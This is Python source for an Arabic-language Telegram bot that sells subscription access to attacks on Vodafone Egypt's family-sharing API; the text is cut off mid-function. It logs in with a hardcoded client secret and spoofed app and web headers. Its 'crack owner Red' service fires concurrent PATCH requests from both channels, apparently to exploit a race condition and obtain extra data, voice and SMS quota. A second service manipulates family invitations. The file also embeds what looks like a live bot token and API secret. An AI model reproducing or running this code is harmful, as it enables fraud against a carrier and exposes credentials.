import asyncio
import json
import os
import time
import random
import logging
from datetime import datetime, timedelta

import requests
import aiohttp
from telegram import (
    Update, InlineKeyboardButton, InlineKeyboardMarkup,
    ReplyKeyboardMarkup, KeyboardButton,
)
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler,
    MessageHandler, filters, ContextTypes,
)
from telegram.request import HTTPXRequest

# ═══════════════════════════════════════════════════════════
# ⚙️ الإعدادات
# ═══════════════════════════════════════════════════════════
BOT_TOKEN = "9137958238:AAE7vQ4jQdYbTf-NB1xAZLy8Xgygu6VZfRY"
SUPER_ADMIN_ID = 8593727596   # ← غيّره لرقمك

DATA_FILE = "data.json"

DEVICE_ID  = "86af4bedcc210c3a"
DIGITAL_ID = "28KMNRPD08EF5"

LOGIN_URL     = "https://mobile.vodafone.com.eg/auth/realms/vf-realm/protocol/openid-connect/token"
MOBILE_CG_URL = "https://mobile.vodafone.com.eg/services/dxl/cg/customerGroupAPI/customerGroup"
WEB_CG_URL    = "https://web.vodafone.com.eg/services/dxl/cg/customerGroupAPI/customerGroup"
USAGE_URL     = "https://mobile.vodafone.com.eg/services/dxl/usage/usageConsumptionReport"

WEB_ORIGIN  = "https://web.vodafone.com.eg"
WEB_REFERER = "https://web.vodafone.com.eg/ar/family"
WEB_USER_AGENT = (
    "Mozilla/5.0 (Linux; Android 13; SM-A165F) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36"
)
WEB_CLIENT_ID = "WebsiteConsumer"

# ── إعدادات الكسر ──
MAX_ATTEMPTS      = 10
WAIT_SECONDS      = 30
VERIFY_RETRIES    = 4
VERIFY_DELAY      = 4
DEFAULT_TEMPLATE_ID = "880"
RETRY_WAITS       = [8, 15, 25]
RESET_VALUES      = (1, 1, 1)
WEB_STAGGER_DELAY = 0.35

# ── إعدادات LiveMsg ──
MIN_EDIT_INTERVAL   = 3.5
HARD_MIN_INTERVAL   = 2.0
TIMER_TICK_INTERVAL = 6
FLOOD_BACKOFF       = 15

# ── إعدادات تعليق الدعوتين ──
CANCEL_NEED_SUCCESS        = 2
CANCEL_WAIT_BETWEEN_ROUNDS = 10
CANCEL_REFRESH_EVERY       = 3
CANCEL_TOKENS_TARGET       = 4
CANCEL_TOKENS_MIN          = 1
CANCEL_LOGIN_MAX_ATTEMPTS  = 2
CANCEL_LOGIN_RETRY_WAIT    = 5
CANCEL_MAX_FAILED_TOKENS   = 2
CANCEL_SYNC_DELAY          = 0.35
CANCEL_STAGGER_MIN         = 2.0
CANCEL_STAGGER_MAX         = 5.0

logging.basicConfig(
    format="%(asctime)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
log = logging.getLogger(__name__)

# ═══════════════════════════════════════════════════════════
# 🗄️ التخزين
# ═══════════════════════════════════════════════════════════
def load_data():
    if not os.path.exists(DATA_FILE):
        return {"users": {}}
    try:
        with open(DATA_FILE, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return {"users": {}}


def save_data(d):
    with open(DATA_FILE, "w", encoding="utf-8") as f:
        json.dump(d, f, ensure_ascii=False, indent=2)


DATA = load_data()


def is_admin(uid):
    return int(uid) == int(SUPER_ADMIN_ID)


def has_access(uid):
    if is_admin(uid):
        return True
    u = DATA["users"].get(str(uid))
    if not u:
        return False
    if u.get("until") is None:
        return True
    try:
        return datetime.fromisoformat(u["until"]) > datetime.now()
    except Exception:
        return False


def add_user_access(uid, days, username=""):
    uid_s = str(uid)
    now = datetime.now()
    if uid_s in DATA["users"]:
        try:
            old = datetime.fromisoformat(DATA["users"][uid_s]["until"]) \
                  if DATA["users"][uid_s]["until"] else now
        except Exception:
            old = now
        base = old if old > now else now
    else:
        base = now
    until = base + timedelta(days=days)
    DATA["users"][uid_s] = {
        "until": until.isoformat(),
        "username": username,
        "added_at": now.isoformat(),
    }
    save_data(DATA)
    return until


def remove_user_access(uid):
    uid_s = str(uid)
    if uid_s in DATA["users"]:
        del DATA["users"][uid_s]
        save_data(DATA)
        return True
    return False


def user_remaining_days(uid):
    if is_admin(uid):
        return "∞"
    u = DATA["users"].get(str(uid))
    if not u or not u.get("until"):
        return None
    try:
        d = datetime.fromisoformat(u["until"]) - datetime.now()
        return max(0, d.days)
    except Exception:
        return None


# ═══════════════════════════════════════════════════════════
# 📱 الأزرار
# ═══════════════════════════════════════════════════════════
BTN_CRACK   = "💥 كسر أونر ريد"
BTN_CANCEL2 = "🗑️ تعليق دعوتين ريد"
BTN_USAGE   = "📊 معرفة نسبة الأونر ريد"
BTN_REDIST  = "🔄 تحويل ريد من فليكس 300"
BTN_ADMIN   = "👑 لوحة التحكم"


def main_keyboard(is_admin_user=False):
    rows = [
        [KeyboardButton(BTN_CRACK), KeyboardButton(BTN_CANCEL2)],
        [KeyboardButton(BTN_USAGE), KeyboardButton(BTN_REDIST)],
    ]
    if is_admin_user:
        rows.append([KeyboardButton(BTN_ADMIN)])
    return ReplyKeyboardMarkup(rows, resize_keyboard=True)


def inline_main():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton(BTN_CRACK,   callback_data="svc_crack")],
        [InlineKeyboardButton(BTN_CANCEL2, callback_data="svc_cancel2")],
        [InlineKeyboardButton(BTN_USAGE,   callback_data="svc_usage")],
        [InlineKeyboardButton(BTN_REDIST,  callback_data="svc_redist")],
    ])


def inline_admin():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("➕ إضافة مشترك", callback_data="adm_add")],
        [InlineKeyboardButton("➖ حذف مشترك", callback_data="adm_del")],
        [InlineKeyboardButton("📋 قائمة المشتركين", callback_data="adm_list")],
        [InlineKeyboardButton("👤 بيانات مشترك", callback_data="adm_info")],
    ])


def no_access_msg():
    return "🚫 <b>مش مسموحلك تستخدم البوت</b>\n\n🔙 ارجع لعمك يضفلك اشتراك"


# ═══════════════════════════════════════════════════════════
# 🌐 Vodafone API
# ═══════════════════════════════════════════════════════════
def login(msisdn, password):
    payload = {
        "grant_type": "password",
        "username": msisdn,
        "password": password,
        "client_secret": "dca0pbLUWXVhXR266Gw1iT5rqwvvJQoN",
        "client_id": "AnaVF",
    }
    headers = {
        "User-Agent": "okhttp/4.12.0",
        "Accept": "application/json, text/plain, */*",
        "Accept-Encoding": "gzip",
        "silentLogin": "true",
        "msisdn": msisdn,
        "x-agent-operatingsystem": "16",
        "clientId": "AnaVodafoneAndroid",
        "Accept-Language": "ar",
        "x-agent-device": "Samsung SM-A165F",
        "x-agent-version": "2026.9.1",
        "x-agent-build": "1212",
        "digitalId": DIGITAL_ID,
        "device-id": DEVICE_ID,
    }
    r = requests.post(LOGIN_URL, data=payload, headers=headers, timeout=30)
    r.raise_for_status()
    return r.json()["access_token"]


def app_headers(owner, token, patch=False):
    return {
        "User-Agent": "okhttp/4.12.0",
        "Connection": "Keep-Alive",
        "Accept": "application/json",
        "Accept-Encoding": "gzip",
        "Authorization": f"Bearer {token}",
        "api-version": "v2",
        "device-id": DEVICE_ID,
        "x-agent-operatingsystem": "16",
        "clientId": "AnaVodafoneAndroid",
        "x-agent-device": "Samsung SM-A165F",
        "x-agent-version": "2026.9.1",
        "x-agent-build": "1212",
        "msisdn": owner,
        "Accept-Language": "ar",
        "Content-Type": "application/json; charset=UTF-8" if patch else "application/json",
    }


def web_headers(owner, token):
    return {
        "User-Agent": WEB_USER_AGENT,
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "ar",
        "Authorization": f"Bearer {token}",
        "api-version": "v2",
        "clientId": WEB_CLIENT_ID,
        "msisdn": owner,
        "Origin": WEB_ORIGIN,
        "Referer": WEB_REFERER,
        "Content-Type": "application/json",
    }


def usage_headers(owner, token):
    h = app_headers(owner, token)
    h["api-host"] = "usageConsumptionHost"
    h["useCase"] = "aggregated"
    return h


def get_family_members(owner, token):
    params = {"type": "Family", "$.parts.member.type": "owner"}
    r = requests.get(MOBILE_CG_URL, params=params,
                     headers=app_headers(owner, token), timeout=30)
    r.raise_for_status()
    return r.json()


def get_current_usage(owner, token):
    params = {"@type": "aggregated", "bucket.product.publicIdentifier": owner}
    r = requests.get(USAGE_URL, params=params,
                     headers=usage_headers(owner, token), timeout=30)
    r.raise_for_status()
    data = r.json()
    usage = {"MI": 0, "Voice": 0, "SMS": 0, "money": 0}
    type_map = {"nc - data": "MI", "nc - voice": "Voice",
                "nc - sms": "SMS", "money": "money"}
    if isinstance(data, list):
        for blk in data:
            if not isinstance(blk, dict):
                continue
            if blk.get("@type") == "OTHERS":
                for item in blk.get("bucket", []):
                    if not isinstance(item, dict):
                        continue
                    key = type_map.get(item.get("usageType"))
                    if not key:
                        continue
                    for b in item.get("bucketBalance", []):
                        if isinstance(b, dict) and b.get("@type") == "Remaining":
                            rv = b.get("remainingValue", {})
                            amt = rv.get("amount", 0) if isinstance(rv, dict) else rv
                            try:
                                usage[key] = int(float(amt))
                            except (ValueError, TypeError):
                                usage[key] = 0
                            break
    return usage


def extract_template_id(data):
    if not isinstance(data, list):
        return None
    for group in data:
        if not isinstance(group, dict):
            continue
        for cat in group.get("category", []):
            if isinstance(cat, dict) and cat.get("listHierarchyId") == "TemplateID":
                v = cat.get("value")
                if v:
                    return str(v)
    return None


def extract_active_members(data, owner):
    found = []
    def walk(node):
        if isinstance(node, dict):
            ids = node.get("id")
            if isinstance(ids, list):
                msisdn = None
                for i in ids:
                    if isinstance(i, dict) and i.get("schemeName") == "MSISDN":
                        msisdn = i.get("value")
                if msisdn and msisdn != owner:
                    status = (node.get("status") or node.get("memberStatus")
                              or node.get("activationStatus") or node.get("state"))
                    ntype = node.get("type")
                    if ntype in (None, "Member") or "Member" in str(ntype):
                        found.append({"msisdn": msisdn, "status": status})
            for v in node.values():
                walk(v)
        elif isinstance(node, list):
            for x in node:
                walk(x)
    walk(data)
    ok = {"1", "ACTIVE", "نشط", "ACTIVATED"}
    out, seen = [], set()
    for m in found:
        if m["status"] is not None and str(m["status"]).upper() in ok:
            if m["msisdn"] not in seen:
                seen.add(m["msisdn"])
                out.append(m)
    return out


def get_family_status(owner, token):
    data = get_family_members(owner, token)
    res = {}
    if not isinstance(data, list):
        return res
    for group in data:
        if not isinstance(group, dict):
            continue
        for m in group.get("parts", {}).get("member", []):
            if not isinstance(m, dict):
                continue
            msisdn = None
            for i in m.get("id", []):
                if isinstance(i, dict) and i.get("schemeName") == "MSISDN":
                    msisdn = i.get("value")
                    break
            if not msisdn or str(m.get("status", "")) != "1":
                continue
            if msisdn in res:
                continue
            chars = {}
            for c in m.get("characteristic", {}).get("characteristicsValue", []):
                try:
                    chars[c.get("characteristicName")] = int(c.get("value", 0))
                except (ValueError, TypeError):
                    chars[c.get("characteristicName")] = 0
            res[msisdn] = {
                "MI": chars.get("MI", 0),
                "Voice": chars.get("Voice", 0),
                "SMS": chars.get("SMS", 0),
            }
    return res


def calculate_targets(usage):
    mi, voice, sms = int(usage["MI"]), int(usage["Voice"]), int(usage["SMS"])
    mb = ((mi // 10000) * 10000) // 2 if mi >= 20000 else max(1, mi // 2)
    mn = ((voice // 1000) * 1000) // 2 if voice >= 2000 else max(1, voice // 2)
    sm = ((sms // 1000) * 1000) // 2 if sms >= 2000 else max(1, sms // 2)
    return mb, mn, sm


def build_reset_payload(owner, member, mb, minutes, sms, template_id):
    return json.dumps({
        "category": [{"listHierarchyId": "TemplateID", "value": str(template_id)}],
        "createdBy": {"value": "MobileApp"},
        "parts": {
            "characteristicsValue": {
                "characteristicsValue": [
                    {"characteristicName": "MI", "value": str(mb)},
                    {"characteristicName": "Voice", "value": str(minutes)},
                    {"characteristicName": "SMS", "value": str(sms)},
                ]
            },
            "member": [
                {"id": [{"schemeName": "MSISDN", "value": owner}], "type": "Owner"},
                {"id": [{"schemeName": "MSISDN", "value": member}], "type": "Member"},
            ],
        },
        "type": "QuotaRedistribution",
    })


def is_2xx(s):
    return isinstance(s, int) and 200 <= s < 300


# ═══════════════════════════════════════════════════════════
# 📨 LiveMsg
# ═══════════════════════════════════════════════════════════
class LiveMsg:
    def __init__(self, bot_msg, op_id, state):
        self.msg = bot_msg
        self.op_id = op_id
        self.state = state
        self.prefix = ""
        self.live = ""
        self.timer_text = ""
        self._last = 0.0
        self._backoff = 0.0

    def ok(self):
        return self.op_id == self.state.op_id and self.msg is not None

    def _compose(self):
        parts = []
        for p in (self.prefix, self.live, self.timer_text):
            if p:
                parts.append(p)
        return "\n\n".join(parts)

    async def render(self, force=False):
        if not self.ok():
            return False
        now = time.monotonic()
        if now < self._backoff:
            return True
        elapsed = now - self._last
        if elapsed < HARD_MIN_INTERVAL:
            return True
        if not force and elapsed < MIN_EDIT_INTERVAL:
            return True
        try:
            await self.msg.edit_text(
                self._compose()[:4000], parse_mode="HTML",
                disable_web_page_preview=True,
            )
            self._last = time.monotonic()
            return True
        except Exception as e:
            s = str(e).lower()
            if "not modified" in s:
                self._last = time.monotonic()
                return True
            if any(k in s for k in ("flood", "retry after", "too many requests")):
                self._backoff = time.monotonic() + FLOOD_BACKOFF
            self._last = time.monotonic()
            return False

    async def set_live(self, t, force=False):
        self.live = t
        return await self.render(force=force)

    async def add_live(self, t, force=False):
        self.live = (self.live.rstrip() + "\n\n" + t) if self.live else t
        return await self.render(force=force)

    async def set_timer(self, t, force=False):
        self.timer_text = t
        return await self.render(force=force)

    async def flush(self):
        if self.live:
            self.prefix = (self.prefix.rstrip() + "\n\n" + self.live.strip()) \
                          if self.prefix else self.live.strip()
            self.live = ""
        self.timer_text = ""


async def timer_live(lm, base_live, seconds):
    await lm.set_live(base_live, force=True)
    end = time.monotonic() + seconds
    while True:
        if not lm.ok():
            return False
        rem = int(end - time.monotonic())
        if rem <= 0:
            break
        bar_fill = int(10 * (seconds - rem) / seconds) if seconds else 0
        bar = "█" * bar_fill + "░" * (10 - bar_fill)
        await lm.set_timer(f"⏱️ متبقي: <b>{rem}</b> ثانية [{bar}]", force=True)
        await asyncio.sleep(min(TIMER_TICK_INTERVAL, rem))
    await lm.set_timer("", force=True)
    await asyncio.sleep(0.3)
    return True


# ═══════════════════════════════════════════════════════════
# 🧠 الحالة
# ═══════════════════════════════════════════════════════════
class UserState:
    def __init__(self):
        self.op_id = 0
        self.stage = None
        self.data = {}
        self.owner = None
        self.password = None
        self.token = None
        self.template_id = None


STATES = {}

def get_state(uid):
    if uid not in STATES:
        STATES[uid] = UserState()
    return STATES[uid]


# ═══════════════════════════════════════════════════════════
# 🚀 Handlers عامة
# ═══════════════════════════════════════════════════════════
async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not has_access(uid):
        await update.message.reply_text(no_access_msg(), parse_mode="HTML")
        return
    s = get_state(uid)
    s.stage = None
    s.op_id += 1
    name = update.effective_user.first_name or "صديقي"
    await update.message.reply_text(
        f"👋 أهلاً <b>{name}</b>\n\nاختار الخدمة من الأزرار تحت 👇",
        parse_mode="HTML",
        reply_markup=main_keyboard(is_admin(uid)),
    )
    await update.message.reply_text(
        "🎛️ <b>لوحة الخدمات</b>",
        parse_mode="HTML",
        reply_markup=inline_main(),
    )


async def cmd_menu(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not has_access(uid):
        await update.message.reply_text(no_access_msg(), parse_mode="HTML")
        return
    await update.message.reply_text(
        "🎛️ <b>لوحة الخدمات</b>",
        parse_mode="HTML",
        reply_markup=inline_main(),
    )


async def cmd_admin(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_admin(uid):
        await update.message.reply_text(no_access_msg(), parse_mode="HTML")
        return
    await update.message.reply_text(
        "👑 <b>لوحة تحكم الأدمن</b>\n\nاختار:",
        parse_mode="HTML",
        reply_markup=inline_admin(),
    )


async def cb_admin(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    if not is_admin(uid):
        await q.message.reply_text(no_access_msg(), parse_mode="HTML")
        return
    data = q.data
    s = get_state(uid)

    if data == "adm_add":
        s.stage = "admin_add"
        await q.message.reply_text(
            "➕ ابعت: <code>USER_ID DAYS</code>\n\nمثال: <code>123456789 30</code>",
            parse_mode="HTML",
        )
    elif data == "adm_del":
        s.stage = "admin_del"
        await q.message.reply_text("➖ ابعت USER_ID للحذف:", parse_mode="HTML")
    elif data == "adm_list":
        if not DATA["users"]:
            await q.message.reply_text("📋 مفيش مشتركين.")
            return
        lines = ["📋 <b>المشتركين:</b>\n"]
        for k, v in DATA["users"].items():
            until = v.get("until") or "∞"
            lines.append(f"• <code>{k}</code> → {until}")
        await q.message.reply_text("\n".join(lines), parse_mode="HTML")
    elif data == "adm_info":
        s.stage = "admin_info"
        await q.message.reply_text("👤 ابعت USER_ID:", parse_mode="HTML")


# ═══════════════════════════════════════════════════════════
# 🛠️ دوال مساعدة للكسر
# ═══════════════════════════════════════════════════════════
async def verify_targets(owner, token, members, target):
    out = {m: (False, None) for m in members}
    for r in range(VERIFY_RETRIES):
        try:
            st = await asyncio.to_thread(get_family_status, owner, token)
        except Exception:
            if r < VERIFY_RETRIES - 1:
                await asyncio.sleep(VERIFY_DELAY)
            continue
        out = {}
        all_ok = True
        for m in members:
            info = st.get(m)
            if not info:
                out[m] = (False, None)
                all_ok = False
                continue
            act = (info["MI"], info["Voice"], info["SMS"])
            ok = act == target
            out[m] = (ok, act)
            if not ok:
                all_ok = False
        if all_ok:
            return out
        if r < VERIFY_RETRIES - 1:
            await asyncio.sleep(VERIFY_DELAY)
    return out


async def run_concurrent_reset(owner, token, m1, m2, mb, mn, sm, template_id):
    jobs = []
    for idx, member in enumerate((m1, m2)):
        payload = build_reset_payload(owner, member, mb, mn, sm, template_id)
        jobs.append({
            "member": member,
            "channel": "أبلكيشن",
            "url": MOBILE_CG_URL,
            "headers": app_headers(owner, token, patch=True),
            "payload": payload,
            "delay": 0.0,
            "order": idx * 2,
        })
        jobs.append({
            "member": member,
            "channel": "ويب",
            "url": WEB_CG_URL,
            "headers": web_headers(owner, token),
            "payload": payload,
            "delay": WEB_STAGGER_DELAY,
            "order": idx * 2 + 1,
        })

    connector = aiohttp.TCPConnector(limit=10, limit_per_host=10, ttl_dns_cache=300)
    async with aiohttp.ClientSession(
        connector=connector,
        timeout=aiohttp.ClientTimeout(total=30, connect=10),
    ) as session:
        async def fire(job):
            if job["delay"] > 0:
                await asyncio.sleep(job["delay"])
            t0 = time.perf_counter()
            try:
                async with session.patch(
                    job["url"], data=job["payload"], headers=job["headers"]
                ) as r:
                    await r.text()
                    elapsed = time.perf_counter() - t0
                    return {
                        "order": job["order"],
                        "member": job["member"],
                        "channel": job["channel"],
                        "status": r.status,
                        "elapsed": elapsed,
                        "ok": is_2xx(r.status),
                    }
            except Exception:
                elapsed = time.perf_counter() - t0
                return {
                    "order": job["order"],
                    "member": job["member"],
                    "channel": job["channel"],
                    "status": "ERR",
                    "elapsed": elapsed,
                    "ok": False,
                }

        tasks = [asyncio.create_task(fire(j)) for j in jobs]
        raw = await asyncio.gather(*tasks, return_exceptions=True)
        cleaned = [x for x in raw if isinstance(x, dict)]
        cleaned.sort(key=lambda x: x["order"])
        return cleaned


def run_single_reset(owner, token, member, mb, mn, sm, template_id):
    payload = build_reset_payload(owner, member, mb, mn, sm, template_id)
    try:
        r = requests.patch(MOBILE_CG_URL, data=payload,
                           headers=app_headers(owner, token, patch=True), timeout=30)
        if is_2xx(r.status_code):
            return ("app", r.status_code)
        if r.status_code != 429:
            return ("app", r.status_code)
    except Exception:
        pass
    try:
        r = requests.patch(WEB_CG_URL, data=payload,
                           headers=web_headers(owner, token), timeout=30)
        return ("web", r.status_code)
    except Exception:
        return ("web", "ERR")


async def reset_in_live(lm, owner, token, member, template_id, cur_vals, reason, base):
    header = (
        f"{base}\n\n🔄 <b>{reason}</b>\n"
        f"📦 من: {cur_vals if cur_vals else '?'}\n"
        f"📦 إلى: {RESET_VALUES}"
    )
    if not await timer_live(lm, header, 8):
        return False, "?", "cancel"

    last_ch, last_st = "?", 0
    for outer in range(len(RETRY_WAITS) + 1):
        if not lm.ok():
            return False, last_ch, "cancel"
        last_ch, last_st = await asyncio.to_thread(
            run_single_reset, owner, token, member, *RESET_VALUES, template_id
        )
        if is_2xx(last_st):
            v = await verify_targets(owner, token, [member], RESET_VALUES)
            if v.get(member, (False,))[0]:
                return True, last_ch, last_st
        if last_st == 429:
            if not await timer_live(lm, header, 10):
                return False, last_ch, "cancel"
            continue
        if outer < len(RETRY_WAITS):
            if not await timer_live(lm, header, RETRY_WAITS[outer]):
                return False, last_ch, "cancel"
    return False, last_ch, last_st


# ═══════════════════════════════════════════════════════════
# 💥 خدمة: كسر أونر ريد
# ═══════════════════════════════════════════════════════════
async def svc_crack_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not has_access(uid):
        return
    s = get_state(uid)
    s.stage = "crack_owner"
    s.op_id += 1
    await update.message.reply_text("📱 ادخل رقم الأونر:")


async def svc_crack_owner(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    s = get_state(update.effective_user.id)
    s.owner = update.message.text.strip()
    s.stage = "crack_pass"
    await update.message.reply_text("🔑 ادخل باسورد الأونر:")


async def svc_crack_pass(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    s = get_state(uid)
    s.password = update.message.text.strip()
    s.stage = None
    s.op_id += 1
    op_id = s.op_id

    msg = await update.message.reply_text("⏳ جاري تسجيل الدخول...")
    try:
        token = await asyncio.to_thread(login, s.owner, s.password)
    except Exception as e:
        await msg.edit_text(f"❌ فشل تسجيل الدخول: {e}")
        return
    s.token = token

    try:
        data = await asyncio.to_thread(get_family_members, s.owner, token)
    except Exception as e:
        await msg.edit_text(f"❌ فشل جلب الأفراد: {e}")
        return

    s.template_id = extract_template_id(data) or DEFAULT_TEMPLATE_ID
    active = extract_active_members(data, s.owner)
    if len(active) < 2:
        await msg.edit_text(f"❌ الأفراد النشطين أقل من 2 (الموجود: {len(active)})")
        return

    try:
        usage_before = await asyncio.to_thread(get_current_usage, s.owner, token)
    except Exception as e:
        await msg.edit_text(f"❌ فشل جلب النسبة: {e}")
        return

    mb, mn, sm = calculate_targets(usage_before)
    m1, m2 = active[0]["msisdn"], active[1]["msisdn"]
    target = (mb, mn, sm)

    active_lines = "\n".join(f"  • {m['msisdn']}" for m in active)
    lm = LiveMsg(msg, op_id, s)
    lm.prefix = (
        f"✅ تم الدخول بنجاح\n\n"
        f"👥 الأفراد النشطين:\n{active_lines}\n\n"
        f"🎯 تم اختيار:\n  • {m1}\n  • {m2}\n\n"
        f"📊 النسبة الحالية: {usage_before['MI']} ميجا | {usage_before['Voice']} دقيقة | {usage_before['SMS']} رسالة\n"
        f"🎯 القيمة المستهدفة :\n   {mb} ميجا | {mn} دقيقة | {sm} رسالة\n\n"
        f"⏳ جاري بدء التنفيذ..."
    )
    await lm.set_live("", force=True)

    try:
        status = await asyncio.to_thread(get_family_status, s.owner, token)
    except Exception:
        status = {}

    for m in (m1, m2):
        info = status.get(m)
        if not info or (info["MI"], info["Voice"], info["SMS"]) != RESET_VALUES:
            cur = (info["MI"], info["Voice"], info["SMS"]) if info else None
            ok, ch, st = await reset_in_live(
                lm, s.owner, token, m, s.template_id, cur,
                f"إرجاع تحضيري {m}", lm.prefix,
            )
            if not ok:
                await lm.set_live(f"❌ فشل الإرجاع التحضيري: {ch} | {st}", force=True)
                return

    lm.prefix = (
        f"{lm.prefix}\n\n"
        f"✅ الفردين على 1/1/1 — جاهزين للبدء\n\n"
        f"✅ {m1}: 1MB / 1د / 1رسالة\n"
        f"✅ {m2}: 1MB / 1د / 1رسالة"
    )
    await lm.set_live("", force=True)

    verified = False
    attempts_done = 0
    for attempt in range(1, MAX_ATTEMPTS + 1):
        if not lm.ok():
            return
        attempts_done = attempt

        attempt_header = (
            f"🚀 محاولة {attempt}/{MAX_ATTEMPTS}\n"
            f"👥 {m1} و {m2}\n"
            f"📦 {mb}MB / {mn}د / {sm}رسالة\n\n"
            f"⚡ aiohttp + asyncio — إطلاق متزامن..."
        )
        await lm.set_live(attempt_header, force=True)

        try:
            results = await run_concurrent_reset(
                s.owner, token, m1, m2, mb, mn, sm, s.template_id
            )
        except Exception as e:
            await lm.add_live(f"📋 نتيجة المحاولة #{attempt}:\n❌ {e}", force=True)
            continue

        grouped = {m1: [], m2: []}
        for item in results:
            grouped.setdefault(item["member"], []).append(item)

        res_lines = [f"📋 نتيجة المحاولة #{attempt}:"]
        member_ok = {}
        for m in (m1, m2):
            items = grouped.get(m, [])
            m_passed = any(x["ok"] for x in items)
            member_ok[m] = m_passed
            res_lines.append(f"{'✅' if m_passed else '❌'} 👤 {m}")
            for x in items:
                mark = "✅" if x["ok"] else "❌"
                code_txt = f"HTTP {x['status']}" if isinstance(x["status"], int) else str(x["status"])
                res_lines.append(f"  {mark} {x['channel']} — {code_txt} | {x['elapsed']:.2f}s")

        attempt_body = attempt_header + "\n\n" + "\n".join(res_lines)
        await lm.set_live(attempt_body, force=True)

        if member_ok.get(m1) and member_ok.get(m2):
            await asyncio.sleep(2)
            v = await verify_targets(s.owner, token, [m1, m2], target)
            if v.get(m1, (False,))[0] and v.get(m2, (False,))[0]:
                verified = True
                break
            vlines = []
            for m in (m1, m2):
                ok_v, act = v.get(m, (False, None))
                vlines.append(f"{'✅' if ok_v else '❌'} {m}: {act}")
            attempt_body = attempt_body + "\n\n🔍 " + "\n".join(vlines)
            await lm.set_live(attempt_body, force=True)

        if attempt < MAX_ATTEMPTS:
            if not await timer_live(lm, attempt_body, WAIT_SECONDS):
                return

    if not verified:
        await lm.set_live(f"❌ فشل الكسر بعد {attempts_done} محاولة", force=True)
        return

    for m in (m1, m2):
        try:
            st = await asyncio.to_thread(get_family_status, s.owner, token)
            info = st.get(m)
            cur = (info["MI"], info["Voice"], info["SMS"]) if info else None
        except Exception:
            cur = None
        await reset_in_live(
            lm, s.owner, token, m, s.template_id, cur,
            f"إرجاع نهائي {m}", lm.prefix,
        )

    await lm.set_live("📊 <b>مقارنة نسبة الأونر قبل/بعد...</b>", force=True)
    try:
        usage_after = await asyncio.to_thread(get_current_usage, s.owner, token)
    except Exception:
        usage_after = None

    diff_text = ""
    if usage_after:
        d_mi = usage_after["MI"] - usage_before["MI"]
        d_vo = usage_after["Voice"] - usage_before["Voice"]
        d_sm = usage_after["SMS"] - usage_before["SMS"]
        diff_text = (
            f"\n\n📊 <b>الأونر قبل/بعد:</b>\n"
            f"  • قبل: {usage_before['MI']}MB | {usage_before['Voice']}د | {usage_before['SMS']}رسالة\n"
            f"  • بعد: {usage_after['MI']}MB | {usage_after['Voice']}د | {usage_after['SMS']}رسالة\n"
            f"  • الفرق: {d_mi:+d}MB | {d_vo:+d}د | {d_sm:+d}رسالة"
        )

    final_v = await verify_targets(s.owner, token, [m1, m2], RESET_VALUES)
    f_lines = []
    for m in (m1, m2):
        ok_v, act = final_v.get(m, (False, None))
        f_lines.append(f"{'✅' if ok_v else '❌'} {m}: {act}")

    await lm.set_live(
        f"🎉 <b>تمت العملية بالكامل!</b>\n"
        f"👤 {m1}\n👤 {m2}\n\n"
        f"🔍 <b>التحقق النهائي:</b>\n" + "\n".join(f_lines) + diff_text,
        force=True,
    )


# ═══════════════════════════════════════════════════════════
# 🗑️ خدمة: تعليق دعوتين ريد
# ═══════════════════════════════════════════════════════════
CANCEL_MOBILE_HEADERS = {
    'User-Agent': "okhttp/4.12.0",
    'Connection': "Keep-Alive",
    'Accept': "application/json",
    'Accept-Encoding': "gzip",
    'api-version': "v2",
    'device-id': DEVICE_ID,
    'x-agent-operatingsystem': "16",
    'clientId': "AnaVodafoneAndroid",
    'x-agent-device': "Samsung SM-A165F",
    'x-agent-version': "2026.9.1",
    'x-agent-build': "1212",
    'Accept-Language': "ar",
    'Content-Type': "application/json; charset=UTF-8",
}

CANCEL_WEB_HEADERS = {
    'Accept': 'application/json',
    'Accept-Language': 'AR',
    'Cache-Control': 'no-cache',
    'Connection': 'keep-alive',
    'Content-Type': 'application/json',
    'Origin': 'https://web.vodafone.com.eg',
    'Referer': 'https://web.vodafone.com.eg/spa/familySharing',
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
    'clientId': 'WebsiteConsumer',
    'api-version': 'v2',
}


def cancel_build_login_headers(msisdn):
    return {
        'User-Agent': "okhttp/4.12.0",
        'Accept': "application/json, text/plain, */*",
        'Accept-Encoding': "gzip",
        'silentLogin': "true",
        'msisdn': msisdn,
        'x-agent-operatingsystem': "16",
        'clientId': "AnaVodafoneAndroid",
        'Accept-Language': "ar",
        'x-agent-device': "Samsung SM-A165F",
        'x-agent-version': "2026.9.1",
        'x-agent-build': "1212",
        'digitalId': DIGITAL_ID,
        'device-id': DEVICE_ID,
    }


def cancel_build_send_payload(owner, member):
    return {
        "category": [
            {"listHierarchyId": "PackageID", "value": "8804"},
            {"listHierarchyId": "TemplateID", "value": "880"},
            {"listHierarchyId": "TierID", "value": "8804"},
        ],
        "parts": {
            "characteristicsValue": {
                "characteristicsValue": [
                    {"characteristicName": "MI", "value": "1"},
                    {"characteristicName": "Voice", "value": "1"},
                    {"characteristicName": "extraMember", "value": "0"},
                ]
            },
            "member": [
                {"id": [{"schemeName": "MSISDN", "value": owner}],  "type": "Owner"},
                {"id": [{"schemeName": "MSISDN", "value": member}], "type": "Member"},
            ],
        },
        "type": "SendInvitation",
    }


def cancel_build_cancel_payload(owner, member):
    return {
        "category": [{"listHierarchyId": "TemplateID", "value": "880"}],
        "createdBy": {"value": "MobileApp"},
        "name": "FlexFamily",
        "parts": {
            "member": [
                {"id": [{"schemeName": "MSISDN", "value": member}], "type": "Member"},
